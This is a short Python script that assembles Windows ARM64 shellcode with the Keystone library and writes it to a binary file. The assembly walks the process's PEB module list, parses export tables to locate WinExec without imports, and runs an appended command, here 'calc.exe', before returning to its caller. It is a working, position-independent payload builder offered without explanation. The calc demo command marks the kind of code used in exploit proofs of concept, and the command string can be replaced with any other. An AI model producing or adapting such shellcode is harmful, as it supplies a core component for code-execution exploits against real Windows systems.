from keystone import Ks, KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN
asm = r"""
    // Windows ARM64: x18 = TEB, TEB+0x60 = PEB
    mov  x28, x30                 // keep the loader's return address
    ldr  x0, [x18, #0x60]         // PEB
    ldr  x0, [x0, #0x18]          // PEB->Ldr
    add  x19, x0, #0x20           // &InMemoryOrderModuleList (list head)
    ldr  x20, [x19]               // first entry (InMemoryOrderLinks)
next_mod:
    cmp  x20, x19
    b.eq not_found
    ldr  x21, [x20, #0x20]        // DllBase (entry+0x30 = links+0x20)
    ldr  w1, [x21, #0x3c]         // e_lfanew
    add  x1, x21, x1
    ldr  w2, [x1, #0x88]          // export directory RVA (PE32+)
    cbz  w2, skip_mod
    add  x2, x21, x2              // IMAGE_EXPORT_DIRECTORY
    ldr  w3, [x2, #0x18]          // NumberOfNames
    ldr  w4, [x2, #0x20]          // AddressOfNames
    add  x4, x21, x4
    movz x9, #0x6957              // "WinExec\0" as a little-endian qword
    movk x9, #0x456e, lsl #16
    movk x9, #0x6578, lsl #32
    movk x9, #0x0063, lsl #48
    mov  x5, #0
name_loop:
    cmp  x5, x3
    b.ge skip_mod
    ldr  w6, [x4, x5, lsl #2]
    add  x6, x21, x6
    ldr  x7, [x6]
    cmp  x7, x9
    b.eq found
    add  x5, x5, #1
    b    name_loop
found:
    ldr  w6, [x2, #0x24]          // AddressOfNameOrdinals
    add  x6, x21, x6
    ldrh w7, [x6, x5, lsl #1]
    ldr  w8, [x2, #0x1c]          // AddressOfFunctions
    add  x8, x21, x8
    ldr  w8, [x8, x7, lsl #2]
    add  x8, x21, x8              // WinExec
    adr  x0, cmd
    mov  x1, #1
    blr  x8
    mov  x0, #0
    mov  x30, x28
    ret
skip_mod:
    ldr  x20, [x20]
    b    next_mod
not_found:
    mov  x0, #1
    mov  x30, x28
    ret
cmd:
"""
ks = Ks(KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN)
enc, _ = ks.asm(asm, 0)
open("arm64_winexec.bin", "wb").write(bytes(enc) + b"calc.exe\x00")
print(len(enc))
